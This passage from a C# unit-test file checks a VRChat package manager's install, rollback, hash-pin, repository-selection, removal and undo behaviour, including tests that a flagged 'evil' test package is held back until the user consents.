        Ok(File.Exists(Path.Combine(d, "package.json")) && File.Exists(Path.Combine(d, "Runtime", "Thing.cs")), "files unpacked");
    }

    // ---- install

    static void Install()
    {
        var f = Standard();
        var path = NewProject();
        var proj = ProjectState.Load(path);
        var o = Opts(f);
        var plan = Planner.ForInstall(f.Catalog(), proj, "com.test.a");
        var files = Installer.Prepare(plan, o);
        Ok(files.All(x => x.Error == null && x.Verdict < Severity.High), "checked clean: " + string.Join("; ", files.Select(x => x.Error ?? x.Verdict.ToString())));
        Installer.Apply(proj, plan, files, o);
        var after = ProjectState.Load(path);
        Ok(after.Installed["com.test.a"].Version.ToString() == "1.0.0" && after.Installed["com.test.b"].Version.ToString() == "1.1.0", "both installed");
        Ok(after.Installed["com.test.a"].Direct && !after.Installed["com.test.b"].Direct, "only a in dependencies");
        Ok(File.Exists(Path.Combine(path, "Packages", "com.test.a", "Runtime", "Thing.cs")), "files in place");
        Ok(!Directory.GetDirectories(Path.Combine(path, "Packages"), ".haetaepm-*").Any(), "no staging left");
        Ok(Pins.Load(o.Paths).Known("com.test.a", "1.0.0") == VpmFetch.Sha256Hex(f.Zips["com.test.a@1.0.0"]), "pin recorded");
    }

    static void Rollback()
    {
        var f = Standard();
        var path = NewProject(installed: new[] { ("com.test.b", "1.0.0", (string)null), ("com.test.pin2", "1.0.0", "{}") });
        var manifestBefore = File.ReadAllBytes(Path.Combine(path, "Packages", "vpm-manifest.json"));
        var proj = ProjectState.Load(path);
        var o = Opts(f);
        o.FailAfterPlacing = 1;
        var plan = Planner.ForInstall(f.Catalog(), proj, "com.test.c");   // updates b to 1.1.0, adds c
        Ok(plan.Steps.Count == 2, "two steps");
        var files = Installer.Prepare(plan, o);
        Throws(() => Installer.Apply(proj, plan, files, o), "fails on purpose", "on purpose");
        Ok(File.ReadAllText(Path.Combine(path, "Packages", "com.test.b", "marker.txt")) == "original 1.0.0", "b restored");
        Ok(!Directory.Exists(Path.Combine(path, "Packages", "com.test.c")), "c not left");
        Ok(File.ReadAllBytes(Path.Combine(path, "Packages", "vpm-manifest.json")).SequenceEqual(manifestBefore), "manifest unchanged");
        Ok(!Directory.GetDirectories(Path.Combine(path, "Packages"), ".haetaepm-*").Any(), "no hidden folders left");
        Ok(Pins.Load(o.Paths).Known("com.test.c", "1.0.0") == null, "no pin for a failed install");
    }

    static void Gate()
    {
        var f = Standard();
        var path = NewProject();
        var proj = ProjectState.Load(path);
        var o = Opts(f);
        var plan = Planner.ForInstall(f.Catalog(), proj, "com.test.evil");
        var files = Installer.Prepare(plan, o);
        Ok(files[0].Verdict == Severity.High, "evil package is 위험 (" + files[0].Verdict + ")");
        Throws(() => Installer.Apply(proj, plan, files, o), "refused without consent", "위험");
        Ok(!Directory.Exists(Path.Combine(path, "Packages", "com.test.evil")), "not installed");
        o.AcceptHigh = true;
        Installer.Apply(proj, plan, files, o);
        Ok(Directory.Exists(Path.Combine(path, "Packages", "com.test.evil")), "installed after consent");
    }

    static void PinMismatch()
    {
        var f = Standard();
        var o = Opts(f);
        Directory.CreateDirectory(o.Paths.DataFolder);
        File.WriteAllText(o.Paths.PinsFile, "com.test.b\t1.1.0\t" + new string('0', 64) + "\t2026-01-01\n");
        var plan = Planner.ForInstall(f.Catalog(), ProjectState.Load(NewProject()), "com.test.b");
        var files = Installer.Prepare(plan, o);
        Ok(files[0].Verdict == Severity.High && files[0].Report.PackageFindings.Any(x => x.RuleId == "pm.pin"), "pin mismatch is 위험");
    }

    static void ListingSha()
    {
        var f = new Fake();
        f.Add("com.test.x", "1.0.0", Pkg("com.test.x", "1.0.0"), shaOverride: new string('a', 64));
        var plan = Planner.ForInstall(f.Catalog(), ProjectState.Load(NewProject()), "com.test.x");
        var files = Installer.Prepare(plan, Opts(f));
        Ok(files[0].Verdict == Severity.High && files[0].Report.PackageFindings.Any(x => x.RuleId == "vcc.fetch.sha"), "listing hash mismatch is 위험");
    }

    static void UnityOpen()
    {
        var f = Standard();
        var path = NewProject();
        var o = Opts(f);
        var temp = Path.Combine(path, "Temp");
        Directory.CreateDirectory(temp);
        // every file of the project but Unity's Temp, with its hash
        string Snap() => string.Join("\n", Directory.GetFiles(path, "*", SearchOption.AllDirectories)
            .Where(x => !x.StartsWith(temp + Path.DirectorySeparatorChar, StringComparison.OrdinalIgnoreCase))
            .OrderBy(x => x, StringComparer.Ordinal).Select(x => x.Substring(path.Length) + " " + VpmFetch.Sha256Hex(File.ReadAllBytes(x))));
        using (new FileStream(Path.Combine(temp, "UnityLockfile"), FileMode.Create, FileAccess.ReadWrite, FileShare.None))
        {
            Ok(ProjectState.Load(path).UnityOpen(), "lock detected");
            var plan = Planner.ForInstall(f.Catalog(), ProjectState.Load(path), "com.test.b", SemVer.Parse("1.0.0"));
            Installer.Apply(ProjectState.Load(path), plan, Installer.Prepare(plan, o), o);
            Ok(File.Exists(Path.Combine(path, "Packages", "com.test.b", "package.json")), "installed while Unity is open");

            // Unity holds a file of the package (a loaded DLL): update and removal stop, and nothing is left half done
            var before = Snap();
            using (new FileStream(Path.Combine(path, "Packages", "com.test.b", "package.json"), FileMode.Open, FileAccess.Read, FileShare.Read))
            {
                var up = Planner.ForInstall(f.Catalog(), ProjectState.Load(path), "com.test.b");
                var files = Installer.Prepare(up, o);
                Throws(() => Installer.Apply(ProjectState.Load(path), up, files, o), "update meets a held file", "Unity");
                Ok(Snap() == before, "update put back whole");
                Throws(() => Installer.Remove(ProjectState.Load(path), Planner.ForRemove(ProjectState.Load(path), "com.test.b"), o), "removal meets a held file", "Unity");
                Ok(Snap() == before, "removal put back whole");
            }
            Ok(!Directory.GetDirectories(Path.Combine(path, "Packages"), ".haetaepm-*").Any(), "no hidden folders left");
            // let go of it: the removal goes through, Unity still open
            Installer.Remove(ProjectState.Load(path), Planner.ForRemove(ProjectState.Load(path), "com.test.b"), o);
            Ok(!Directory.Exists(Path.Combine(path, "Packages", "com.test.b")), "removed once nothing is held");
        }
        Ok(!ProjectState.Load(path).UnityOpen(), "closed lock is not open");
    }

    static void PickRepo()
    {
        var a = new Fake(); a.Add("com.test.x", "1.0.0", Pkg("com.test.x", "1.0.0"));
        var b = new Fake(); b.Add("com.test.x", "2.0.0", Pkg("com.test.x", "2.0.0"));
        var both = new Fake(); both.Zips["com.test.x@1.0.0"] = a.Zips["com.test.x@1.0.0"]; both.Zips["com.test.x@2.0.0"] = b.Zips["com.test.x@2.0.0"];
        const string A = "https://a.invalid/index.json", B = "https://b.invalid/index.json";
        var path = NewProject();
        var o = Opts(both);
        Dictionary<string, SemVer> X(string v = null) => new Dictionary<string, SemVer> { ["com.test.x"] = v == null ? null : SemVer.Parse(v) };
        Dictionary<string, string> From(string key) => new Dictionary<string, string> { ["com.test.x"] = key };

        var cat = Two(a, b, Origins.Load(o.Paths));
        Ok(cat.Providers("com.test.x").Select(r => r.Name).SequenceEqual(new[] { "Repo A", "Repo B" }), "both offer it");
        Ok(cat.DefaultProvider("com.test.x")?.Name == "Repo B", "unpicked: the newest version's");

        // picked A: A's 1.0.0, though B has a newer one
        var pA = Planner.ForInstall(cat, ProjectState.Load(path), X(), false, From(A));
        Ok(pA.Ok && pA.Steps[0].Package.ToString() == "com.test.x 1.0.0" && pA.Steps[0].Package.Repo.Name == "Repo A" && pA.Moved.Count == 0, "A's: " + string.Join("; ", pA.Errors));
        Installer.Apply(ProjectState.Load(path), pA, Installer.Prepare(pA, o), o);
        Ok(Origins.Load(o.Paths).TryGet("com.test.x", out var key, out _) && key == A, "A is now its repository");

        // later picked B: B's 2.0.0, still asked about since another publisher is trusted now
        var cat2 = Two(a, b, Origins.Load(o.Paths));
        Ok(cat2.DefaultProvider("com.test.x")?.Name == "Repo A", "unpicked now: where it came from");
        var pB = Planner.ForInstall(cat2, ProjectState.Load(path), X(), false, From(B));
        Ok(pB.Ok && pB.Steps[0].Package.ToString() == "com.test.x 2.0.0" && pB.Moved.Count == 1 && pB.Moved[0].Contains("Repo B"), "B's, asked about: " + string.Join("; ", pB.Moved));
        Throws(() => Installer.Apply(ProjectState.Load(path), pB, Installer.Prepare(pB, o), o), "not without AcceptMoved", null);

        // a picked repository is the only one: no version of another's, and none from a repository that lacks it
        Ok(!Planner.ForInstall(cat2, ProjectState.Load(path), X("2.0.0"), false, From(A)).Ok, "B's version number from A: no");
        Ok(!Planner.ForInstall(cat2, ProjectState.Load(path), X(), false, From("https://elsewhere.invalid/index.json")).Ok, "a repository without it: no");
        // a pick only speaks for the package it was made for
        var pDep = Planner.ForInstall(cat2, ProjectState.Load(path), new Dictionary<string, SemVer> { ["com.test.y"] = null }, false, From(B));
        Ok(!pDep.Ok, "no such package, pick or not");
    }

    static void PlanMany()
    {
        var f = Standard();
        f.Add("com.test.a", "1.1.0", Pkg("com.test.a", "1.1.0", "{\"com.test.b\":\"1.1.0\"}"), "{\"com.test.b\":\"1.1.0\"}");
        var proj = ProjectState.Load(NewProject(installed: new[] { ("com.test.b", "1.0.0", (string)null), ("com.test.a", "1.0.0", "{\"com.test.b\":\"1.0.0\"}") }));
        var plan = Planner.ForInstall(f.Catalog(), proj, new Dictionary<string, SemVer> { ["com.test.a"] = null, ["com.test.b"] = null });
        Ok(plan.Ok, "ok: " + string.Join("; ", plan.Errors));
        Ok(plan.Steps.Count == 2 && plan.Steps[0].Package.ToString() == "com.test.b 1.1.0" && plan.Steps[1].Package.ToString() == "com.test.a 1.1.0", "b then a, both newest: " + string.Join(", ", plan.Steps.Select(s => s.Package)));
        Ok(plan.Steps.All(s => s.Direct), "both asked for");
    }

    static void OfficialExempt()
    {
        var f = new Fake();
        f.Add("com.vrchat.testsdk", "1.0.0", Pkg("com.vrchat.testsdk", "1.0.0", script: EvilScript));
        f.Add("com.vrchat.badhash", "1.0.0", Pkg("com.vrchat.badhash", "1.0.0", script: EvilScript), shaOverride: new string('b', 64));

        // VRChat's own listing, the file the listing names: shown as 위험, installed without the box
        var path = NewProject();
        var proj = ProjectState.Load(path);
        var o = Opts(f);
        var plan = Planner.ForInstall(f.Catalog(official: true, vrchatOfficial: true), proj, "com.vrchat.testsdk");
        var files = Installer.Prepare(plan, o);
        Ok(files[0].Verdict == Severity.High, "still 위험");
        Ok(files[0].TrustedOfficial && !files[0].NeedsConsent, "no consent needed");
        Installer.Apply(proj, plan, files, o);
        Ok(Directory.Exists(Path.Combine(path, "Packages", "com.vrchat.testsdk")), "installed without AcceptHigh");

        // the curated listing (official, but other people's packages): the box is asked
        var cur = Installer.Prepare(Planner.ForInstall(f.Catalog(official: true, vrchatOfficial: false), ProjectState.Load(NewProject()), "com.vrchat.testsdk"), Opts(f));
        Ok(cur[0].NeedsConsent, "curated still needs consent");

        // official listing, but the file is not the one it names
        var bad = Installer.Prepare(Planner.ForInstall(f.Catalog(official: true, vrchatOfficial: true), ProjectState.Load(NewProject()), "com.vrchat.badhash"), Opts(f));
        Ok(!bad[0].TrustedOfficial && bad[0].NeedsConsent, "hash mismatch needs consent");

        // official listing, but this version came with another file before
        var po = Opts(f);
        Directory.CreateDirectory(po.Paths.DataFolder);
        File.WriteAllText(po.Paths.PinsFile, "com.vrchat.testsdk\t1.0.0\t" + new string('0', 64) + "\t2026-01-01\n");
        var pinned = Installer.Prepare(Planner.ForInstall(f.Catalog(official: true, vrchatOfficial: true), ProjectState.Load(NewProject()), "com.vrchat.testsdk"), po);
        Ok(!pinned[0].TrustedOfficial && pinned[0].NeedsConsent, "pin mismatch needs consent");
    }

    static void Remove()
    {
        var path = NewProject(installed: new[] { ("com.test.b", "1.0.0", (string)null), ("com.test.a", "1.0.0", "{\"com.test.b\":\"1.0.0\"}") });
        var proj = ProjectState.Load(path);
        var o = Opts(new Fake());
        Installer.Remove(proj, Planner.ForRemove(proj, "com.test.a"), o);
        var after = ProjectState.Load(path);
        Ok(!after.Installed.ContainsKey("com.test.a") && after.Installed.ContainsKey("com.test.b"), "a removed from manifest, b kept");
        Ok(!Directory.Exists(Path.Combine(path, "Packages", "com.test.a")), "folder gone");
        var backup = Directory.GetDirectories(o.Paths.BackupsFolder, "*", SearchOption.AllDirectories).FirstOrDefault(d => Path.GetFileName(d) == "com.test.a");
        Ok(backup != null && File.ReadAllText(Path.Combine(backup, "marker.txt")) == "original 1.0.0", "backup kept");
        // and the removal can be undone
        var last = Backups.Undoable(o.Paths, ProjectState.Load(path), out var why);
        Ok(last != null && last.Summary.StartsWith("제거"), "removal is undoable: " + why);
        Backups.Undo(ProjectState.Load(path), last, o);
        var back = ProjectState.Load(path);
        Ok(back.Installed.ContainsKey("com.test.a") && File.ReadAllText(Path.Combine(path, "Packages", "com.test.a", "marker.txt")) == "original 1.0.0", "a is back, same files");
    }

    static void Undo()
    {
        var f = Standard();
        var path = NewProject(installed: ("com.test.b", "1.0.0", null));
        var manifest = Path.Combine(path, "Packages", "vpm-manifest.json");
        var before = File.ReadAllBytes(manifest);
        var o = Opts(f);
        var proj = ProjectState.Load(path);
        string why;
        Ok(Backups.Undoable(o.Paths, proj, out why) == null, "nothing to undo yet");

        // c needs b >= 1.1.0: b is updated, c is added
        var plan = Planner.ForInstall(f.Catalog(), proj, "com.test.c");
        Installer.Apply(proj, plan, Installer.Prepare(plan, o), o);
        var last = Backups.Undoable(o.Paths, ProjectState.Load(path), out why);
        Ok(last != null && last.Placed.Count == 2 && last.Kept.SequenceEqual(new[] { "com.test.b" }), "the install is recorded: " + why);

        Backups.Undo(ProjectState.Load(path), last, o);
        Ok(File.ReadAllBytes(manifest).SequenceEqual(before), "manifest is the very file it was");
        Ok(!Directory.Exists(Path.Combine(path, "Packages", "com.test.c")), "the added package is gone");
        Ok(File.ReadAllText(Path.Combine(path, "Packages", "com.test.b", "marker.txt")) == "original 1.0.0", "b is the old folder again");
        Ok(Directory.Exists(Path.Combine(last.Dir, "packages", "com.test.b")), "the backup itself is untouched");
        Ok(!Directory.GetDirectories(Path.Combine(path, "Packages"), ".haetaepm-*").Any(), "no staging left");

        // the undo can be undone (redo)
        var redo = Backups.Undoable(o.Paths, ProjectState.Load(path), out why);
        Ok(redo != null && redo.Summary.StartsWith("되돌리기"), "undo is undoable: " + why);
        Backups.Undo(ProjectState.Load(path), redo, o);
        var again = ProjectState.Load(path);
        Ok(again.Installed["com.test.c"].Version.ToString() == "1.0.0" && again.Installed["com.test.b"].Version.ToString() == "1.1.0", "redo puts the install back");

        // something else changed the project since: refuse
        File.AppendAllText(manifest, " ");
        Ok(Backups.Undoable(o.Paths, ProjectState.Load(path), out why) == null && why.Contains("다른 곳"), "changed elsewhere: not undoable");
    }
}
